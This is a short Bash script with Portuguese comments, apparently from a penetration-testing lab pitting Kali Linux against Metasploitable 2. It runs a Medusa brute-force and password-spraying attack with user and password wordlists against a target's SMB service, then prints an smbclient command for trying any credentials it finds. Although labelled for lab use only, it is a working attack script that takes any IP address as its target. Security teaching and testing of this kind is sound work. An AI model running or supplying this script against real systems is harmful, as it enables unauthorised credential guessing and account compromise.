#!/bin/bash
# ataque_medusa_smb.sh
# Ataque de forca bruta / password spraying contra o servico SMB usando Medusa
# Uso exclusivo em laboratorio controlado (Kali Linux x Metasploitable 2)
#
# Uso: ./ataque_medusa_smb.sh <IP_DO_ALVO>

ALVO="$1"
USUARIOS="../wordlists/usuarios.txt"
SENHAS="../wordlists/senhas.txt"
THREADS=4

if [ -z "$ALVO" ]; then
  echo "Uso: $0 <IP_DO_ALVO>"
  exit 1
fi

echo "[*] Iniciando ataque de forca bruta com Medusa contra $ALVO (modulo smbnt) ..."
medusa -h "$ALVO" -U "$USUARIOS" -P "$SENHAS" -M smbnt -t "$THREADS"

echo ""
echo "[*] Ataque finalizado. Valide manualmente qualquer credencial encontrada com:"
echo "    smbclient -L //$ALVO -U '<usuario>%<senha>'"
